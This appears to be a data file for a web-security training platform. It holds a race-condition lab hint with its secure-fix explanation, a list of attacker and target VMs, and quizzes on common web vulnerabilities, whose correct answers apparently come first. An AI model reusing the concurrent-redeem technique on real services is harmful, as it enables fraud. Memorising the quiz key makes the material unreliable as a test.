      'On high price and discount are server-authoritative (only capped server coupons like SAVE20 apply, not enough). The single-use WELCOME promo (+250) redeems with a check-then-act gap: fire many /api/redeem at once (the ⚡ Redeem ×20 button, or Burp Intruder single-packet) so they all pass the "already redeemed?" check before any commits — the wallet is credited several times. Push it past 500, then buy the vault at the honest price. Sequentially you only get one +250 (350 < 500).',
    ],
    impossible:
      'The secure build makes price and discount server-authoritative (client unitPrice/discountPercent are ignored; only a validated, capped server coupon applies) AND makes the promo redemption atomic — the redemption is claimed synchronously BEFORE the await, so a burst of concurrent requests yields exactly one winner and the rest get 409. One +250 leaves you at 350, short of the 500 vault, and no client-supplied price/discount is honored. Lesson: decide value on the server, range-check every field, and make use-once/buy-once/limited-stock operations atomic (unique constraint, INSERT ... ON CONFLICT, SELECT ... FOR UPDATE, compare-and-set, or a per-key lock) so the claim has no time-of-check-to-time-of-use gap.',
  },
];

// Machine Labs — deployable virtual machines (front-end only for now; the
// deploy/backend orchestration lands later). `role` drives the chip colour:
// attacker (green) vs target (red).
export const MACHINES = [
  {
    id: 'kali', name: 'Kali Linux', icon: 'terminal', os: 'LINUX', role: 'attacker',
    desc: 'Full offensive toolkit — Metasploit, Burp Suite, nmap, and 600+ tools preloaded.',
    specs: '2 vCPU · 4 GB RAM',
  },
  {
    id: 'vulnhub', name: 'VulnHub Machines', icon: 'target', os: 'LINUX', role: 'target',
    desc: 'Community boot-to-root vulnerable VMs to practice full exploitation chains.',
    specs: '1 vCPU · 2 GB RAM',
  },
  {
    id: 'winserver', name: 'Windows Server', icon: 'server', os: 'WINDOWS', role: 'target',
    desc: 'Active Directory lab — enumerate, escalate privileges, and pivot across a domain.',
    specs: '4 vCPU · 8 GB RAM',
  },
  {
    id: 'winmachine', name: 'Windows Machine', icon: 'windows', os: 'WINDOWS', role: 'target',
    desc: 'Standalone Windows workstation for privilege escalation and post-exploitation.',
    specs: '2 vCPU · 4 GB RAM',
  },
];

export function getLabsByModule(moduleId) {
  return LABS.filter(lab => lab.module === moduleId);
}

export function getLabById(id) {
  return LABS.find(lab => lab.id === id);
}

export function getDifficultyColor(difficulty) {
  const colors = {
    easy: '#44ff44',
    medium: '#ffaa00',
    hard: '#ff4444',
  };
  return colors[difficulty] || '#888';
}

export function getTotalPoints() {
  return LABS.reduce((sum, lab) => sum + lab.points, 0);
}

// Post-lab quiz questions (no answers — server-authoritative)
export const QUIZZES = {
  1: [
    { q: 'What HTTP header mitigates session fixation?', opts: ['Set-Cookie with HttpOnly', 'X-Frame-Options', 'Content-Security-Policy', 'Strict-Transport-Security'] },
    { q: 'Credential stuffing exploits which human behavior?', opts: ['Password reuse across sites', 'Using weak passwords', 'Sharing credentials verbally', 'Writing passwords down'] },
    { q: 'What is the primary defense against credential stuffing?', opts: ['Rate limiting and CAPTCHA', 'HTTPS only', 'Disabling cookies', 'Changing the login URL'] },
    { q: 'Which HTTP header helps block automated logins?', opts: ['Retry-After', 'X-Content-Type-Options', 'Content-Security-Policy', 'X-Frame-Options'] },
    { q: 'What is "password spraying"?', opts: ['Trying one password against many accounts', 'Using a dictionary of common passwords', 'Encrypting passwords before testing', 'Testing on a sandbox first'] },
  ],
  2: [
    { q: 'What is session fixation?', opts: ['Attacker sets a known session ID before user logs in', 'Session expires too quickly', 'Session ID is encrypted', 'Session token is too short'] },
    { q: 'How do you prevent session fixation?', opts: ['Regenerate session ID after login', 'Use longer session IDs', 'Disable all cookies', 'Use HTTP instead of HTTPS'] },
    { q: 'Which cookie attribute makes it inaccessible to JavaScript?', opts: ['HttpOnly', 'Secure', 'SameSite', 'Domain'] },
    { q: 'What does the SameSite cookie attribute prevent?', opts: ['Cross-site request forgery', 'SQL injection', 'Buffer overflow', 'DNS spoofing'] },
    { q: 'When does the attacker set the session ID in fixation?', opts: ['Before the victim authenticates', 'After the victim logs in', 'During server startup', 'When the session expires'] },
  ],
  3: [
    { q: 'What does a UNION injection do?', opts: ['Combines results from two or more SELECT queries', 'Drops database tables', 'Escalates database privileges', 'Encrypts query output'] },
    { q: 'How many columns must a UNION SELECT match?', opts: ['Exactly the same number as the original query', 'At least one', 'Exactly 3', 'It does not matter'] },
    { q: 'What tool is commonly used to automate SQL injection?', opts: ['sqlmap', 'nmap', 'Wireshark', 'Metasploit'] },
    { q: 'What error indicates UNION injection might be possible?', opts: ['Column count mismatch error', '404 Not Found', 'Connection timeout', 'DNS resolution failure'] },
    { q: 'Which SQL keyword combines results from multiple queries?', opts: ['UNION', 'JOIN', 'INTERSECT', 'GROUP BY'] },
  ],
  4: [
    { q: 'What makes SQL injection "blind"?', opts: ['The application does not return query results directly', 'The database is hidden behind a firewall', 'No SQL error messages are shown', 'The injection uses encrypted queries'] },
    { q: 'In boolean-based blind SQLi, how is data extracted?', opts: ['By observing true/false responses to conditional queries', 'By reading error messages', 'By dumping the entire database', 'By using UNION statements'] },
    { q: 'What is time-based blind SQLi?', opts: ['Injecting delays to infer true/false conditions', 'Timing how fast queries execute', 'Using time-based encryption', 'Waiting for session expiry'] },
    { q: 'Which function does sqlmap use for time-based injection?', opts: ['SLEEP() or WAITFOR DELAY', 'DELAY()', 'WAIT()', 'PAUSE()'] },
    { q: 'Blind SQLi is harder to detect because:', opts: ['No visible output or errors are returned', 'It uses HTTPS', 'It targets only read-only queries', 'It requires physical access'] },
  ],
  5: [
    { q: 'What is second-order SQL injection?', opts: ['Malicious input stored and used in a later query', 'A second attempt at the same injection', 'Injection through a proxy server', 'SQL injection in a subquery'] },
    { q: 'Why is second-order injection harder to detect?', opts: ['The payload is stored in the database before execution', 'It only works on weekends', 'It requires admin privileges', 'It uses encoded payloads'] },
    { q: 'Which query type is second-order injection typically stored in?', opts: ['INSERT or UPDATE queries', 'SELECT queries only', 'DELETE queries', 'DROP queries'] },
    { q: 'A common second-order injection vector is:', opts: ['User registration fields used later in queries', 'GET parameters in URLs', 'HTTP headers only', 'Cookie values'] },
    { q: 'Parameterized queries prevent second-order injection by:', opts: ['Separating SQL logic from data at execution time', 'Encrypting the database', 'Using longer column names', 'Disabling error messages'] },
  ],
  6: [
    { q: 'What is reflected XSS?', opts: ['Script injected via URL parameters and reflected in the response', 'Script stored permanently in the database', 'Script that runs only on the server', 'Script embedded in a browser extension'] },
    { q: 'Where is a reflected XSS payload typically found?', opts: ['In the URL or form input reflected back in the page', 'In the database', 'In server logs only', 'In HTTP cookies'] },
    { q: 'Which header helps prevent XSS by restricting script sources?', opts: ['Content-Security-Policy', 'X-Content-Type-Options', 'Cache-Control', 'Transfer-Encoding'] },
    { q: 'What does HTML entity encoding prevent?', opts: ['Injection of HTML/script tags', 'SQL injection', 'Buffer overflow', 'CSRF attacks'] },
    { q: 'Reflected XSS requires the victim to:', opts: ['Click a crafted link', 'Upload a file', 'Install malware', 'Share their password'] },
  ],
  7: [
    { q: 'What is stored XSS?', opts: ['Script permanently stored on the server and served to other users', 'Script reflected in URL parameters', 'Script that runs only locally', 'Script in HTTP headers'] },
    { q: 'Stored XSS is more dangerous than reflected XSS because:', opts: ['It affects all users who view the infected page', 'It requires a VPN', 'It only works on mobile devices', 'It needs physical access'] },
    { q: 'A common storage vector for stored XSS is:', opts: ['Comment fields, forum posts, user profiles', 'URL query strings', 'HTTP response headers', 'DNS records'] },
    { q: 'Which defense validates and sanitizes input before storage?', opts: ['Input validation and output encoding', 'Using HTTPS only', 'Disabling JavaScript', 'Changing the server port'] },
    { q: 'What makes stored XSS persistent?', opts: ['The payload is saved in the database or file system', 'The payload is encrypted', 'The payload expires after 24 hours', 'The payload is stored in RAM only'] },
  ],
  8: [
    { q: 'What is DOM-based XSS?', opts: ['XSS where the payload executes entirely in the client browser via DOM manipulation', 'XSS stored in the database', 'XSS reflected from server error messages', 'XSS that only affects the DOM server'] },
    { q: 'Which JavaScript APIs are common DOM XSS sinks?', opts: ['innerHTML, document.write, eval', 'console.log, setTimeout, setInterval', 'JSON.parse, Array.map, Object.keys', 'fetch, XMLHttpRequest, WebSocket'] },
    { q: 'What is the difference between source and sink in DOM XSS?', opts: ['Source is where attacker input enters; sink is where it executes', 'Source is the database; sink is the browser', 'Source is HTTPS; sink is HTTP', 'Source is the server; sink is the CDN'] },
    { q: 'Which client-side source is a common DOM XSS entry point?', opts: ['location.hash, document.referrer', 'CSS stylesheets', 'Web fonts', 'HTTP cookies'] },
    { q: 'Why is DOM XSS not visible in server logs?', opts: ['The payload never reaches the server — it executes in the browser', 'Server logs are encrypted', 'DOM XSS only works offline', 'Server logs are deleted hourly'] },
  ],
  9: [
    { q: 'What is a filter bypass in XSS context?', opts: ['Technique to evade input sanitization or WAF rules', 'Using a VPN to bypass geolocation', 'Bypassing SSL certificate validation', 'Circumventing DNS filtering'] },
    { q: 'Which encoding can bypass basic XSS filters?', opts: ['HTML entity encoding, Unicode normalization, case variation', 'Base64 encoding only', 'Gzip compression', 'URL-safe encoding only'] },
    { q: 'A WAF can be bypassed by:', opts: ['Polymorphic payloads that change form while maintaining execution', 'Using only GET requests', 'Adding more parameters', 'Reducing payload length'] },
    { q: 'What is a polyglot XSS payload?', opts: ['A payload that works across multiple contexts and injection points', 'A payload written in multiple languages', 'A payload that requires multiple browsers', 'A payload that targets multiple users'] },
    { q: 'Why might a filter block <script> but miss <img onerror>?', opts: ['The filter only checks for specific tags, not event handlers', 'Event handlers are always safe', 'Browsers block img tags', 'SQL injection prevents it'] },
  ],
  10: [
    { q: 'What is IDOR?', opts: ['Insecure Direct Object Reference — accessing resources by manipulating identifiers', 'A type of SQL injection', 'A session management flaw', 'A file upload vulnerability'] },
    { q: 'How is IDOR exploited?', opts: ['Changing ID parameters to access other users data', 'Brute-forcing passwords', 'Injecting SQL into login forms', 'Intercepting SSL traffic'] },
    { q: 'Which is an IDOR vulnerability?', opts: ['GET /api/users/123 shows any users data with ?id= parameter', 'POST /api/login with valid credentials', 'GET /api/labs with no authentication', 'PUT /api/users/me with a JWT'] },
    { q: 'What is the primary defense against IDOR?', opts: ['Authorization checks on every resource access', 'Using HTTPS', 'Changing the API URL', 'Adding CAPTCHA'] },
    { q: 'Horizontal privilege escalation means:', opts: ['Accessing another users resources at the same permission level', 'Gaining admin access', 'Escaping a sandbox', 'Running code on the server'] },
  ],
  11: [
    { q: 'What is vertical privilege escalation?', opts: ['Gaining higher privileges than authorized (e.g., member to admin)', 'Accessing another users account', 'Bypassing rate limiting', 'Decrypting HTTPS traffic'] },
    { q: 'Which OWASP category covers broken function-level authorization?', opts: ['API1 — Broken Object Level Authorization', 'API5 — Broken Function Level Authorization', 'API3 — Excessive Data Exposure', 'API9 — Improper Assets Management'] },
    { q: 'A common vertical privesc vector is:', opts: ['Calling admin endpoints without proper role verification', 'Using a strong password', 'Enabling HTTPS', 'Using a firewall'] },
    { q: 'Defense against vertical privesc requires:', opts: ['Server-side authorization checks on every privileged action', 'Client-side access control only', 'Disabling all admin endpoints', 'Using HTTP cookies'] },
    { q: 'What makes vertical privesc more severe than horizontal?', opts: ['It grants access to privileged functions, not just other users data', 'It is harder to detect', 'It only works on mobile', 'It requires physical access'] },
  ],
  12: [
    { q: 'What is unrestricted file upload?', opts: ['Allowing users to upload files without proper validation, enabling RCE', 'Uploading files to a CDN', 'Downloading files from a server', 'Encrypting uploaded files'] },
    { q: 'What is the most dangerous outcome of unrestricted file upload?', opts: ['Remote code execution by uploading a web shell', 'Increased storage usage', 'Slower server performance', 'Higher bandwidth costs'] },
    { q: 'Which file extension is most dangerous to allow?', opts: ['.php, .jsp, .asp', '.txt, .csv', '.jpg, .png', '.pdf, .doc'] },
    { q: 'How can you prevent uploading executable files?', opts: ['Validate file extension, MIME type, and scan content', 'Only use HTTPS', 'Disable JavaScript', 'Use a CDN'] },
    { q: 'What does "server-side file validation" mean?', opts: ['Checking file type/size/content on the server, not trusting client checks', 'Validating files in the browser only', 'Using JavaScript file readers', 'Checking the file name'] },
  ],
  13: [
    { q: 'What is a Content-Type bypass?', opts: ['Uploading a dangerous file with a safe MIME type to evade filters', 'Changing the URL content type', 'Bypassing HTTPS encryption', 'Skipping CAPTCHA verification'] },
    { q: 'How does a Content-Type bypass work?', opts: ['The server trusts the declared MIME type instead of actual content', 'The file is encrypted before upload', 'The server ignores all headers', 'The browser runs all files as safe'] },
    { q: 'An attacker uploads HTML as image/png to:', opts: ['Bypass file type restrictions and execute the HTML as a script', 'Make the file download faster', 'Reduce storage costs', 'Improve rendering speed'] },
    { q: 'Defense against Content-Type bypass includes:', opts: ['Validating actual file content, not just declared MIME type', 'Only allowing GET requests', 'Disabling all uploads', 'Using HTTP instead of HTTPS'] },
    { q: 'What is a MIME sniffing attack?', opts: ['Browser ignores declared Content-Type and interprets based on content', 'Server sniffs network packets', 'Browser downloads files automatically', 'MIME types are encrypted'] },
  ],
  14: [
    { q: 'What is directory traversal?', opts: ['Accessing files outside the web root by manipulating file paths with ../', 'Browsing directories in a web browser', 'Downloading files from a CDN', 'Navigating through database records'] },
    { q: 'Which character sequence is used for directory traversal?', opts: ['../ (dot-dot-slash)', '// (double slash)', '..\\ (backslashes)', '~~ (tilde tilde)'] },
    { q: 'A common target of directory traversal is:', opts: ['/etc/passwd or other sensitive system files', 'JavaScript files', 'CSS stylesheets', 'Image files'] },
    { q: 'How do you prevent directory traversal?', opts: ['Canonicalize paths and verify they stay within the allowed directory', 'Disable all file reads', 'Use HTTPS only', 'Change the web server port'] },
    { q: 'What does path canonicalization do?', opts: ['Resolves ../ and symlinks to the real absolute path', 'Encodes the path in base64', 'Hashes the path for storage', 'Reverses the path string'] },
  ],
  15: [
    { q: 'What is a null byte bypass?', opts: ['Using %00 to truncate a filename and bypass extension checks', 'Injecting null SQL queries', 'Sending null HTTP headers', 'Using null encryption keys'] },
    { q: 'Why does a null byte truncate filenames in some systems?', opts: ['C-style string functions treat \\0 as end-of-string', 'The database ignores null bytes', 'Browsers filter them out', 'HTTP strips null bytes'] },
    { q: 'In this lab, what file contains the flag?', opts: ['secret.cfg (bypassing the .txt extension enforcement)', 'flag.txt', 'admin.php', 'config.json'] },
    { q: 'How do you prevent null byte injection?', opts: ['Validate and reject inputs containing null bytes', 'Use HTTPS only', 'Disable file uploads', 'Change the file extension'] },
    { q: 'The appended .txt extension bypass works because:', opts: ['The null byte terminates the string before .txt is appended', 'The server ignores extensions', 'Browsers remove .txt automatically', 'The file system does not support .txt'] },
  ],
  16: [
    { q: 'What is OS command injection?', opts: ['Injecting shell commands through user input passed to a system shell', 'Injecting SQL into a database', 'Injecting HTML into a web page', 'Injecting JavaScript into the browser'] },
    { q: 'Which function is commonly vulnerable to command injection?', opts: ['child_process.exec() in Node.js', 'JSON.parse()', 'Array.map()', 'Math.random()'] },
    { q: 'Shell metacharacters used for injection include:', opts: ['; | & ` $()', '< > = +', '# @ ! ~', '[ ] { }'] },
    { q: 'What is the best defense against command injection?', opts: ['Use parameterized APIs that avoid shell interpretation', 'Disable all network access', 'Use a firewall', 'Change the server password'] },
    { q: 'Why is command injection dangerous on a server?', opts: ['It can execute arbitrary OS commands with the servers privileges', 'It only affects the clients browser', 'It slows down the server', 'It uses more bandwidth'] },
  ],
  17: [
    { q: 'What is blind command injection?', opts: ['Command injection where no output is returned to the attacker', 'Injection that only works on blind dates', 'A type of XSS', 'SQL injection without error messages'] },
    { q: 'How do you exfiltrate data in blind command injection?', opts: ['Out-of-band: send data via DNS, HTTP, or wget beacon', 'Read it from the database', 'Use SQL UNION queries', 'Decrypt the response'] },
    { q: 'In this lab, what command is executed on the server?', opts: ['nslookup <user_input>', 'curl <user_input>', 'ping <user_input>', 'cat <user_input>'] },
    { q: 'What is out-of-band exfiltration?', opts: ['Sending stolen data through a separate channel', 'Reading data from the same request', 'Using encryption to hide data', 'Storing data in cookies'] },
    { q: 'A wget beacon in blind command injection is used to:', opts: ['Exfiltrate data by making the server fetch an attacker URL', 'Download malware to the server', 'Upload files to the server', 'Restart the web service'] },
  ],
  18: [
    { q: 'What is SSRF?', opts: ['Server-Side Request Forgery — making the server fetch attacker-controlled URLs', 'A type of SQL injection', 'A client-side vulnerability', 'A file upload issue'] },
    { q: 'Why is SSRF dangerous on internal networks?', opts: ['The server can reach internal services not exposed to the internet', 'It only affects external websites', 'It requires physical access', 'It only works on Linux'] },
    { q: 'In this lab, where is the flag stored?', opts: ['An internal service on loopback:8081 at /admin/keys', 'In a public database', 'On a CDN', 'In a cookie'] },
    { q: 'How do you discover internal services via SSRF?', opts: ['Try accessing localhost and internal IPs from the vulnerable endpoint', 'Use nmap from your local machine', 'Scan the public internet', 'Check DNS records'] },
    { q: 'SSRF prevention includes:', opts: ['Whitelisting allowed URLs and blocking internal/private IPs', 'Using HTTPS only', 'Disabling all HTTP methods', 'Changing the server port'] },
  ],
  19: [
    { q: 'What is a JWT?', opts: ['JSON Web Token — a signed token for authentication', 'Java Web Token', 'JavaScript Web Transfer', 'Joint Wireless Terminal'] },
    { q: 'What is the "alg:none" JWT attack?', opts: ['Forcing the algorithm to none to bypass signature verification', 'Using a weak password', 'Brute-forcing the token', 'Stealing the cookie'] },
    { q: 'If a JWT uses HMAC but the server expects RSA, what happens?', opts: ['The attacker can forge tokens by signing with the public key', 'The token is automatically rejected', 'The server crashes', 'Nothing — it is safe'] },
    { q: 'How do you prevent JWT algorithm confusion?', opts: ['Whitelist allowed algorithms server-side, never trust the header', 'Use longer tokens', 'Disable JWTs', 'Use only GET requests'] },
    { q: 'What is the purpose of the JWT signature?', opts: ['Ensure the token has not been tampered with', 'Encrypt the payload', 'Store user data', 'Speed up authentication'] },
  ],
  20: [
    { q: 'What is business logic exploitation?', opts: ['Abusing application logic flaws to manipulate intended behavior', 'Hacking the database directly', 'Brute-forcing passwords', 'Performing XSS attacks'] },
    { q: 'Why are business logic flaws hard to detect with automated tools?', opts: ['They are valid requests — the logic is wrong, not the syntax', 'They use encryption', 'They require VPN access', 'They only work on weekends'] },
    { q: 'In this lab, how can you buy the Vault Pass for fewer credits?', opts: ['Manipulate the unitPrice field in the checkout request', 'Use a coupon code', 'Brute-force the payment gateway', 'Intercept the HTTPS traffic'] },
    { q: 'What is a race condition in business logic?', opts: ['Two requests processed simultaneously bypassing single-use checks', 'A slow server response', 'A database timeout', 'An expired session'] },
    { q: 'Business logic vulnerabilities fall under which OWASP category?', opts: ['A04:2021 — Insecure Design', 'A01:2021 — Broken Access Control', 'A03:2021 — Injection', 'A05:2021 — Security Misconfiguration'] },
  ],
};
